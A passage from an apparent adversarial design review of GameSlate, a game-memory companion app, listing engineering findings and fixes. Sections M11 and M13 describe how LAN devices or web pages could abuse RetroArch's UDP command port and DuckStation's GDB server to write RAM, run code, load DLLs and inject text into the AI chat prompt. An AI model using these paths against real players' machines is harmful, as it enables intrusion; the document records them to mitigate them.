  streets break any global Y-band scheme.
- **OoT / SoH:** static scene collision is only part of the walkable world. Elevators, platforms,
  pushable blocks, the **Forest Temple twisted corridor**, and the **Water Temple's changing water
  level** are dynamic collision ("DynaPoly" actors), so they're **absent from the static mesh**.
  Many dungeons are vertical spirals (Water Temple's central tower, Spirit Temple, Ganon's Tower).
- **Y-slicing fails** on ramps and stairs (a ramp from y=200 to y=400 is cut in half, and the
  player "changes floor" halfway up and the map flips), on split-level rooms, and on any room whose
  floor straddles the band boundary.
- **Region and version skew:** the reference SoH install uses an **OoT Europe Beta GameCube *Debug*
  ROM**. Debug ROMs contain extra and debug scenes, and geometry can differ from retail. **MQ
  dungeons have entirely different layouts.** A single "the" map per scene in a CDN registry will
  be wrong for some users.
- **Heading conventions:** OoT yaw is a signed 16-bit binary angle (`0x10000` = 360°, 0 = facing
  +Z). PD uses its own convention. SVG's y-down axis flips handedness, so a naive
  `headingOffsetDeg` produces **mirrored** turning: right turns rotate the arrow left. A single
  offset can't fix a handedness flip; you need a sign.

**Fixes:**

1. **Segment floors by room ID first, geometry second.** Both engines expose the current room at
   runtime (the PD player prop's room list; OoT `roomCtx.curRoom.num`). Build per-room polygons,
   group rooms into display layers with **hand-reviewable** layer assignment, and pick the floor at
   runtime from **current room → layer**, using Y only to break ties.
2. Treat continuously connected sloped surfaces as one layer, using connected-component analysis
   on the floor graph, cutting only where vertical separation exceeds a threshold at the *same*
   (x, z).
3. Add **hysteresis** to floor switching (stay on the current layer until the player has been
   clearly in another layer's room or band for at least 500 ms).
4. Add `dynamicGeometry` annotations in the manifest for actor-driven surfaces, drawn as dashed
   regions.
5. Express transforms as a full 2×3 matrix **plus `headingSign: ±1`**, and have CI assert the
   rotation direction using the verify-loop "turn right" fixture.
6. Key maps by `(gameId, romVariant, mqFlag, sceneId)`. Generating them locally (C9) solves most of
   this automatically.

---

### H7. Mobile lock screen, background suspension and Wi-Fi stalls versus a protocol with no sequencing

**Reality:**

- **iOS** suspends JavaScript within seconds of the screen locking or the app being switched, and
  the WebSocket is torn down. **Android Chrome** throttles background tabs and eventually freezes
  them.
- This PC's Wi-Fi has **huge tx retries and variable capacity**. TCP doesn't drop on Wi-Fi
  trouble; it **stalls**. A stalled WebSocket looks "open" for tens of seconds, with
  `readyState === OPEN` and no data.
- The wire protocol has **no sequence numbers, no session epoch, and no server heartbeat.** After a
  reconnect, the client can apply a `state:patch` meant for an older snapshot, or miss the
  `state:full` it needed.
- At 5 Hz position plus 1 Hz state, a slow client causes the server's per-socket send buffer to
  grow without bound. Node's `ws` will happily queue megabytes of obsolete positions.

**Fixes:**

1. **Protocol additions:**
   - `hello` carries `sessionId` (a random value per daemon start or game session) and
     `protocolVersion`.
   - Every frame carries a monotonic `seq`.
   - A patch is applied only if `patch.baseSeq === client.lastSeq`; otherwise the client requests,
     or waits for, a `state:full`.
   - The server sends an app-level `heartbeat` every 2 s. The client treats 5 s of silence as dead,
     closes the socket and reconnects. (Browsers can't send WS protocol pings, so it has to be an
     app-level message.)
2. **Reconnect** with exponential backoff and jitter (0.5 s → 10 s cap). Force an immediate
   reconnect on `visibilitychange` → visible, `pageshow` and `online`.
3. **Server backpressure:** position is latest-value-wins. If `ws.bufferedAmount` is above a
   threshold, coalesce: drop queued position frames and keep only the newest. Never drop discrete
   events (objectives, inventory); send them reliably, or roll them into the next `state:full`.
4. Add an **event log** frame type (`event: item_gained`, `objective_completed`, `stage_entered`
   with timestamps) and persist it in IndexedDB. *"Catch me up — what was I doing?"* needs history,
   not just the current snapshot.

---

### H8. Gamescope capture: `x11grab` likely doesn't see what's on the TV

**Claim under review:** *"`ffmpeg -f x11grab` captures live PNG frames."*

**Reality:** Under Gamescope, games render into an Xwayland surface whose buffers Gamescope
composites, or scans out directly, itself. Capturing the Xwayland root window with `x11grab`
commonly returns **black, stale or partial frames** for GL/Vulkan clients, because the pixels never
live in the root window's X framebuffer **(verify on this box's gamescope version)**. Which of
`:0` and `:1` holds the game isn't fixed either: Steam's client is on one Xwayland, and games can
land on either. The output is also 3840×2160 at the TV's resolution, so each PNG is 10–25 MB, which
fills a disk that is already at 93%.

**Fixes:**

1. **Capture from Gamescope itself:** use its PipeWire output node (the same mechanism Steam uses
   for recording and Remote Play) via `gst-launch-1.0 pipewiresrc` or `ffmpeg` with PipeWire input,
   or Gamescope's built-in screenshot facility. Spike both on day 1.
2. **Discover the game's display** from `/proc/<game-pid>/environ` (`DISPLAY=`) instead of
   hardcoding `:0`/`:1`.
3. Downscale at capture (`-vf scale=960:-1`) and save JPEG, not PNG. Rotate and delete artifacts
   automatically.
4. Don't depend on `ffmpeg` and `xdotool` being in the immutable image. A frzr update can drop
   them. Use a pinned Flatpak or distrobox, or a static `ffmpeg` in `~/.local/share/gameslate/bin`.

---

### H9. Headless testing: `SDL_VIDEODRIVER=dummy` can't run an OpenGL 3 game

**Reality:** The PD port needs an **OpenGL 3.0+ context**. SDL's `dummy` video driver provides no
GL context, so the game fails at init, the same way it did over SSH
(`Could not init SDL: No available video device`). Xvfb isn't installed, and `/usr` is read-only.

**Fixes:**

1. **Nested headless Gamescope** (`gamescope --backend headless -W 1280 -H 720 -- ./pd.pal.x86_64
   --boot-stage N --no-sound`), if the installed Gamescope supports the headless backend
   **(verify the version)**. It renders on the real GPU with no output and gives you an isolated
   Xwayland for scoped input (C8 fix 2).
2. Otherwise, use Xvfb plus Mesa llvmpipe **inside distrobox** (slow, but deterministic and fully
   isolated).
3. **Account for PAL timing:** PD PAL runs game logic at 50 Hz. "Stick forward for 1.5 s" covers a
   different distance on PAL and NTSC. Assert *direction and order of magnitude*, never absolute
   distance.

---

### H10. SDL, Steam Input and controller slot hijack with Bluetooth pads

**Reality:** Inside the Gamescope session, **Steam Input** grabs physical controllers, exposes its
own virtual pads, and sets `SDL_GAMECONTROLLER_IGNORE_DEVICES` in the environment of games it
launches, to hide the raw devices. A new uinput device triggers Steam's "controller connected"
handling, overlay toasts and per-controller config. Games launched over SSH (not via Steam) see the
raw devices, including the Stadia pad (`js1`) and the flaky 8BitDo/`hid-nintendo` device. So "which
pad is player 1" differs depending on how the game was launched. The doc's statement that
`/dev/uinput` has a `user:gamer:rw-` ACL is a **logind `uaccess` ACL, which exists only while
`gamer` holds the active seat.** If the autologin session isn't active (Steam crashed, the session
is restarting, the box was booted to desktop), the ACL is gone and the harness fails with `EACCES`.

**Fixes:**

1. Always launch test games **outside Steam**, with explicit
   `SDL_GAMECONTROLLER_IGNORE_DEVICES_EXCEPT=<harness VID/PID>`.
2. Check uinput access at harness start, with a clear error message: "no active seat session;
   uaccess ACL missing".
3. Combined with C8: refuse to run if physical pads are connected.

---

### H11. Registry and decoder version skew: two release trains with no compatibility contract

**Claim under review:** decoders live in the daemon; metadata lives in the GitHub registry and
*"go[es] live to users immediately without updating the PC daemon."*

**Reality:** There are two independently versioned artifacts and no compatibility contract between
them:

- A registry PR renames objective key `reprogram_taxi` → `taxi_reprogram`. Every user on an older
  daemon now sees raw IDs or blank checklists.
- A new daemon emits `roomId` for a game, but the registry manifest still uses `yRange`-only
  floors, or the other way round.
- jsDelivr caches **branch** references aggressively (hours, sometimes longer), so different
  phones see different registry versions for a while after a merge. "Live immediately" isn't true
  even on its own terms.
- GitHub or jsDelivr is down, blocked, or rate-limited, or the household network filters it: the
  app can't resolve a single item name, even though the PC is right there.

**Fixes:**

1. **Each plugin declares `stateSchemaVersion` per game.** Registry manifests declare
   `requiresStateSchema: ">=2 <3"`. The client picks the newest registry manifest compatible with
   the connected daemon's declared version.
2. **Version the registry paths** (`registry/v2/games/...`) and **pin by release tag or commit
   SHA** (`cdn.jsdelivr.net/gh/<org>/gameslate@registry-2026.11.26/...`). Publish a small
   `channels.json` (`stable` → tag) with a short TTL, so updates are deliberate and atomic.
3. **Bundle a registry snapshot inside the daemon release** and serve it from `/registry/` as the
   fallback. Online fetch becomes an upgrade, not a dependency. It also means the dev override and
   production use the same code path.
4. **Never load decoder code from the registry.** Remote code that reads process memory is
   malware-shaped. Decoders ship in signed daemon releases only.
5. The client renders unknown IDs gracefully (`reprogram_taxi` → "Reprogram taxi") and logs a
   skew warning.

---

### H12. "Steam AppID" detection misidentifies games on this exact box

**Reality:** TimeSplitters 2 Redux on the reference box runs **inside Homefront: The Revolution**
(`223100`), the same AppID the architecture doc uses as its example. `SteamAppId=223100` would
identify the process as Homefront, load Homefront metadata, and (if a Homefront plugin ever exists)
attach a Homefront memory decoder to TS2 Redux. Mods, total conversions and launchers routinely
break the AppID ↔ game mapping in the same way.

**Fix:** Identification needs **(AppID AND exe build-id) or (exe build-id alone)**, never AppID
alone. Let plugins declare negative matches (for example `notIf: { cmdlineContains: "TimeSplitters2" }`).

---

### H13. Pairing and lifecycle on an appliance: there's nowhere to show the QR code

**Claim under review:** *"QR-code output in daemon logs/CLI (`gameslate status`)."*

**Reality:** ChimeraOS boots straight into the Gamescope session on a TV. No terminal is visible,
and nobody reads daemon logs from the sofa. The design also never says **how the daemon starts**:
no systemd unit, no session dependency, no restart policy, and nothing about what happens when
Gamescope restarts, the user switches to desktop mode, or HA powers the box off via
`/actions/poweroff`.

**Fixes:**

1. Ship a **`systemd --user` unit** (`~/.config/systemd/user/gameslate.service`, `Restart=on-failure`,
   `WantedBy=default.target`, `loginctl enable-linger gamer` documented). It survives frzr updates
   because it lives in `$HOME`.
2. **Pairing surface:** register a **"GameSlate Pairing" non-Steam shortcut** via the Chimera YAML
   mechanism already used for PD. Launching it shows a full-screen QR code (from a tiny SDL or
   browser kiosk page) on the TV. Alternatively, expose the pairing URL as an HA sensor or
   dashboard card, since HA is already integrated.
3. Handle `SIGTERM` cleanly: broadcast `game:stopped` / `daemon:shutdown` so phones show "PC
   powered off" instead of "connection lost".

---

## MEDIUM

### M1. Next.js `output: 'export'` is the wrong tool for a single-screen SPA served over flaky Wi-Fi

**Reality:** Static export brings App Router RSC payload files, trailing-slash and route-file
mapping quirks the custom static server has to replicate, no dynamic routes without
`generateStaticParams`, a disabled `next/image`, and a framework bundle measured in hundreds of KB.
**All of it is served from the PC over the problematic Wi-Fi link on every cold load**, with no
Service Worker to cache it (C3). There is one screen with tabs; nothing about it needs Next.

**Fix:** **Vite + Preact (or Svelte/Solid)**: a single `index.html` plus content-hashed assets with
`Cache-Control: immutable`, hash routing, and a target of **under 100 KB gzipped**. Serving is a
10-line static handler with correct MIME types and CSP (C1).

---

### M2. Node SEA + `koffi` + esbuild don't combine into "a single executable"

**Reality:**

- SEA embeds **one JavaScript script**. It doesn't natively `require()` a `.node` addon from inside
  the blob. `koffi` is a native addon that ships per-platform prebuilds and resolves them
  dynamically, and esbuild can't bundle `.node` files and will break the dynamic `require` unless
  it's marked external.
- The workable pattern is: embed the `.node` file as a SEA asset (`sea.getAsset`), write it to a
  temp or cache directory at startup, then `process.dlopen` it. That's fragile, runs into
  `noexec /tmp` mounts, and AV software dislikes it.
- Unsigned Windows SEA binaries that call `OpenProcess`/`ReadProcessMemory` **match the heuristic
  profile of game trainers and cheats.** Expect SmartScreen warnings, Defender quarantines and
  false-positive reports.
- An SEA is the whole Node runtime (about 90–120 MB on disk). On a disk that's 93% full, that's not
  nothing.

**Fixes:**

1. **Linux:** no native code is needed (`/proc` via `node:fs`). Ship a **portable Node runtime plus
   `gameslate.cjs`** in `~/.local/share/gameslate/`, or an SEA *without* any addons.
2. **Windows:** ship Node, the bundle and `koffi`'s prebuilt `.node` side by side in a zip or MSI,
   rather than as an SEA. **Code-sign** the release. Submit binaries to Microsoft's false-positive
   portal before every release.
3. Keep FFI behind an interface (`MemoryReader`) so Linux builds never import `koffi`.

---

### M3. The resource-budget claims are untested marketing

**Reality:** Node's baseline RSS is already about 40–50 MB before `ws`, ELF parsing and plugins.
"<0.1% CPU" at 5 Hz `pread` plus JSON diffing is plausible. *"AoB scan across `.text` in ~5 ms"*
isn't, for a 50–200 MB Proton game in JavaScript; expect hundreds of ms. The numbers are harmless
until they become a promise in the README.

**Fix:** Replace estimates with a measured `gameslate bench` result from the reference box, and
publish those numbers with hardware attached.

---

### M4. Phone rendering cost: 5 Hz React re-renders of a large SVG

**Reality:** If the pin's position lives in React state and the floorplan SVG is a child of the
same tree, every 200 ms the app re-reconciles a 10–30 KB SVG. That causes jank on mid-range
Android, and battery drain over a 3-hour session with the screen kept on (C3).

**Fix:** Render the floorplan once, as an `<img>` (which C1 needs anyway). Put the pin in a separate
absolutely-positioned element moved with `transform` via `requestAnimationFrame`, interpolating
between the 5 Hz samples. Keep position out of React state entirely.

---

### M5. The 3-point affine calibration is ill-conditioned and assumes an orthographic, distortion-free map

**Reality:** Three points give an exact affine fit with **zero residual and zero error estimate.**
A 30-unit standing error at one landmark warps the whole map, and nothing reports it. If the three
landmarks are nearly collinear, the fit is numerically unstable. Community maps are often hand-drawn
and non-affine (stretched corridors), so no affine transform can align them globally.

**Fix:** Collect **N ≥ 4 points** and do a least-squares fit. Report RMS residual per point, and
reject calibrations above a threshold or with a poor condition number. For hand-drawn maps, allow
**piecewise transforms per room** (room-node mode) rather than pretending one affine fits all.

---

### M6. `yRange` in the calibration output contradicts room-based floor selection

**Reality:** The manifest example (`"yRange": [-500, 350]`) bakes Y-slicing into the schema, which
is the approach H6 shows fails. Once community manifests use it, removing it becomes a breaking
change.

**Fix:** Make the schema `layer: { rooms: [...], yRange?: [...], priority }` from v1, with rooms
first and Y as a tiebreaker.

---

### M7. Layer 2 CI "walkable point inside polygon" can't catch the most common bugs

**Reality:** Two reference points (spawn and exit) can't detect a mirrored axis when both points
lie near the mirror line, a 180° rotation of a symmetric room, or a wrong scale where both points
still land inside a large polygon.

**Fix:** Require **at least 3 non-collinear landmarks per layer** and assert **orientation**: the
signed area of the projected landmark triangle must match the sign in world space, which catches
mirroring. Use the verify-loop "turn right" fixture to assert the heading sign (H6).

---

### M8. "Multimodal visual inspection" isn't a test

**Reality:** An LLM judging "does Joanna's position match the pin?" is nondeterministic and
unreproducible, and it gives opinions with a confident tone. Using it as a CI gate creates flaky
failures, or worse, flaky passes.

**Fix:** Treat it as an **advisory artifact** for human review only. Gate on programmatic
assertions. Where you need a visual check, compare the in-game HUD stage name or objective text by
OCR against expected strings: deterministic and cheap.

---

### M9. Fixtures from live captures may contain more than "watched struct bytes"

**Reality:** "~1–8 KB, zero copyrighted game assets" is a promise that depends on discipline. Raw
struct dumps can include pointers (meaningless and leaky across runs), text tables, or setup data
derived from the ROM. Fixtures captured from a randomizer seed embed that seed's spoiler log
contents.

**Fix:** Fixtures store **decoded fields plus the minimal raw bytes**, with pointers zeroed. CI
checks a size cap, and fixture generation is scripted (no hand-edited dumps).

---

### M10. LLM provider churn: model IDs, CORS policies and headers will rot

**Reality:** Model names deprecate on a schedule of months. Browser CORS support is a vendor policy
that can change; Anthropic's opt-in header is literally named "dangerous". Gemini supports API keys
in the query string, which ends up in proxy logs and browser history if used.

**Fixes:**

1. Put model lists and default models in the **registry** (`providers.json`), not in the app
   bundle.
2. Send Gemini keys in the `x-goog-api-key` header, never in `?key=`.
3. Wrap the three providers behind one streaming interface with a contract test that runs weekly in
   CI against real endpoints (using maintainer keys with spend caps).
4. Use prompt caching where the provider supports it. The system prompt and hint graph are stable
   per area, so this cuts cost and latency for chip taps.

---

### M11. RetroArch UDP and PINE are unauthenticated control channels

**Reality:** `network_cmd_enable` opens a UDP command port that accepts **write and control**
commands (`WRITE_CORE_MEMORY`, `QUIT`, …) from any local process, and from the LAN if it's bound
beyond loopback. The runbook tells users to enable it without mentioning that.

**Fix:** The runbook must state "bind to `127.0.0.1` only", and the daemon must only ever send
`READ_CORE_MEMORY` and `GET_STATUS`. Add a unit test asserting that the emulator client can't
construct write commands.

**Measured (the netcmd spike, 2026-12-16, RetroArch 1.22.2), severity high for a player who
turns the port on:** 1.22.2 binds the port to every interface (`socket_init(..., NULL, ...)`,
`AI_PASSIVE`; `ss` showed `0.0.0.0:<port>`; a read sent from another machine was answered), and
there is no way to bind it to loopback before RetroArch master's unreleased
`network_cmd_bind_address`. Any device on the Wi-Fi can then read and write the game's RAM, quit
or crash RetroArch (`GET_STATUS` segfaults 1.22.2), read folder paths that name the user
(`GET_CONFIG_PARAM`), load a core from any path (`LOAD_CORE`; on Windows a `\\host\share` DLL, by
source reading), and read RetroArch's own memory past the console's RAM (`READ_CORE_RAM 1ffff0 48`
returned an ELF header). Who: a device on the player's network. GameSlate doesn't open the port;
the tester's setup turns it on.

**Fix** (`docs/specs/netcmd.md`, #20). Built: GameSlate sends only `VERSION`,
`READ_CORE_MEMORY` and `READ_CORE_RAM` (never `GET_STATUS`), to `127.0.0.1` only, each read
bounded to the console's RAM and its core's regions (NETCMD-01..04, 09), and the daemon logs a
warning while the port listens beyond the machine (NETCMD-18). Not built: the tester's setup
(#23, step 5), which adds, with the player's yes, a Windows Firewall inbound **block** rule for
UDP 55355 on every profile (block wins over an earlier "Allow" click's rule; loopback isn't
filtered, so GameSlate still reads) and writes `network_cmd_bind_address = "127.0.0.1"` on a
RetroArch that has it. The port stays on while the player plays. Until that setup exists the
tester's build isn't handed over without the rule's command
(`New-NetFirewallRule -DisplayName "RetroArch command port (block)" -Direction Inbound -Protocol
UDP -LocalPort 55355 -Action Block -Profile Any`), and Settings doesn't show the warning yet
(NETCMD-19). On Linux the route is for development only.

**Built (2026-12-16, `docs/specs/windows.md`):** the tester's setup script adds, with the
player's yes, inbound block rules for UDP 55355 on every profile and for RetroArch's program,
and turns the port on only behind them with Windows Firewall on for every profile; its undo
removes them only once the port is off (WINDOWS-15, 16, 19).

---

### M12. Windows inbound firewall and network profile

**Reality:** On first `listen(0.0.0.0:4310)`, Windows shows a firewall prompt. If the network is
classified as **Public**, inbound is blocked even after the user clicks Allow on the wrong
checkbox. The phone gets a silent timeout, and the user blames the app.

**Fix:** The installer adds a scoped firewall rule (Private profile, TCP 4310). `gameslate doctor`
checks the network profile and reachability, and prints a specific fix.

**Built for the tester (2026-12-16, WINDOWS-17):** the setup script allows TCP 4310 for the zip's
own `node.exe` on Private networks from the local subnet only, blocks that `node.exe` on Public
and Domain networks, lists earlier rules Windows' own prompt made for it, and says when the
network is Public. `gameslate doctor` isn't built.

---

### M13. DuckStation's GDB server is writable by web pages

**Reality (2026-12-17, `docs/specs/duckstation.md`, DuckStation `latest` 2026-12-12):** the GDB
server GameSlate reads DuckStation through listens on `127.0.0.1` only, but with no
authentication, and its parser skips bytes that aren't a packet. A web page can post an HTTP body
to `127.0.0.1:2345` carrying `M` (write RAM), `G`/`P` (registers, the program counter), `Z` and a
lone `\x03` (pause). With the program counter a page runs its own code in the emulated console,
which can write the memory card that DuckStation saves to a file on the PC. It can't read
anything back. Chrome's local-network blocking stops it; browsers without it don't. RAM a page
writes is what the plugin decodes, which reaches the AI prompt with chat on; a pack copying text
out of RAM would carry the page's words there, and the prompt doesn't mark game state untrusted.
Who: any web page the player visits while the port is on. GameSlate doesn't open the port; the
player does, off by default.

**Fix:** GameSlate's own client sends only `m` reads of main RAM and one `c` (DUCK-01..06).
Not built: the tester's setup doesn't turn the port on, and the README's words for it (DUCK-13)
wait for the maintainer's acceptance of the risk. Open: game state marked as untrusted data in
the chat's prompt.

---

## LOW / NIT

| ID | Finding | Fix |
|---|---|---|
| **L1** | The docs hardcoded the PC's LAN address in many places, which reads like a design dependency on one DHCP lease (see C2). | Use `<pc-host>` in the design docs and keep the real IP in the host runbook only. |
| **L2** | The Layer 3 "verified live on 2026-11-26" has no artifact: no commit, no log, no screenshot. | Link the captured composite and logs, or reword it as "planned". |
| **L3** | "0% idle CPU" contradicts the 0.3 Hz process scanner. | Say "negligible", and measure it (M3). |
| **L4** | `fs.read` with a `position` above 2⁵³ is impossible on x86-64 user space (47-bit), but the doc should state why `number` is safe, or use `bigint` positions for future-proofing on 57-bit LA57 kernels. | Use `bigint` positions in the reader primitive. |
| **L5** | "Emulated GameCube/PS2 RAM has no ASLR; fixed offsets" is true *in guest space*. Host-side Dolphin/PCSX2 memory is dynamically mapped, so it only holds through the IPC path. | Clarify that emulator reads are guest-address via IPC, never host `/proc/<pid>/mem`. |
| **L6** | `romSerials: ["NPDE","NPDP","NPDJ"]` are N64 cartridge IDs, which the native PD port never exposes. They only matter for emulator plugins. | Split the alias schema into `nativeBuilds` (build-ids) and `romIds` (for emulator plugins). |
| **L7** | The PD artwork note says the wiki `.jpg` is really WebP. Any registry pipeline that infers type from extension inherits this bug. | Sniff magic bytes and never trust extensions, for registry icons too. |
| **L8** | The README index lists `adversarial-review.md` as "critique & responses", but there's no process for responses. | Use the response tracker table below and require every CRITICAL/HIGH item to have an owner and a decision before v0.1. |

---

## Consolidated Re-Architecture (Recommended Baseline)

```text
┌──────────────────────────── Gaming PC ────────────────────────────┐
│ gameslate-run %command%  (ancestor launcher; no ptrace_scope=0)   │
│   └─ game (child)  ── optional upstream --state-socket (H2) ──┐   │
│                                                               ▼   │
│ gameslate daemon (systemd --user, portable Node, no koffi on Linux)│
│   • identify by /proc/<pid>/exe build-id  (H1, H5, H12)           │
│   • offset tables keyed by build-id+region; refuse unknown (H1)   │
│   • phase model + seqlock reads + plausibility gates (H3, H4)     │
│   • RAM = truth; .sav = bootstrap with provenance (C6)            │
│   • local map extraction from user's ROM/.o2r → cache (C9, H6)    │
│   • bundled registry snapshot at /registry/ (H11)                 │
│   • WS: Origin check + pairing token + seq/epoch/heartbeat (C4,H7)│
│   • strict CSP, hashed assets, mDNS name, fixed port (C1, C2)     │
└───────────────────────────────────────────────────────────────────┘
          │ http://slate-chimeraos.local:4310  (DHCP reservation!)
          │ optional: https://<host>.<tailnet>.ts.net (secure tier, C3)
          ▼
┌──────────────────────────── Phone ────────────────────────────────┐
│ Vite/Preact SPA <100 KB (M1)                                      │
│ • SVG as <img>, pin layer separate, rAF interpolation (C1, M4)    │
│ • gated hint graph filtered client-side before LLM (C7)           │
│ • rando/MQ detection disables static hints (C7)                   │
│ • NoSleep video fallback for wake lock (C3)                       │
│ • export/import of settings+history (C2)                          │
│ • registry pinned by tag + SHA-256 per file (C1, H11)             │
└───────────────────────────────────────────────────────────────────┘
```

### Spikes to run before writing product code

Ordered so that the riskiest unknowns get answered first. Each one is half a day or less on
`chimeraos`.

1. **Save freshness:** does SoH write `.sav` on item pickup? Is the write atomic? What's the actual
   path? (C6)
2. **Ancestor read:** does `gameslate-run` read `/proc/<child>/mem` under `ptrace_scope=1` when
   launched from Steam/Chimera? Is the game in a separate PID namespace? (C5)
3. **Gamescope capture:** `x11grab` vs PipeWire vs the built-in screenshot. Which one returns real
   pixels? (H8)
4. **Headless:** does the installed Gamescope support `--backend headless` with PD? (H9)
5. **Layout drift:** diff `offsetof()` for `g_Vars` and `player` across the last 10 upstream port
   commits and across PAL and NTSC. (H1)
6. **SoH binary:** is the AppImage's inner binary stripped? Is `gPlayState`/`gSaveContext` in
   `.symtab`? (H5)
7. **Phone matrix:** Wake Lock fallback, `.local` resolution, and the HTTP interstitial behaviour
   on the household's actual iOS and Android devices. (C2, C3)

---

## Response Tracker

| ID | Severity | Owner | Decision (accept / mitigate / reject) | Link to PR / ADR |
|---|---|---|---|---|
| C1 | CRITICAL | | | |
| C2 | CRITICAL | | | |
| C3 | CRITICAL | | | |
| C4 | CRITICAL | | | |
| C5 | CRITICAL | | | |
| C6 | CRITICAL | | | |
| C7 | CRITICAL | | | |
| C8 | CRITICAL | | | |
| C9 | CRITICAL | | | |
| H1–H13 | HIGH | | | |
| M1–M12 | MEDIUM | | | |
| L1–L8 | LOW | | | |
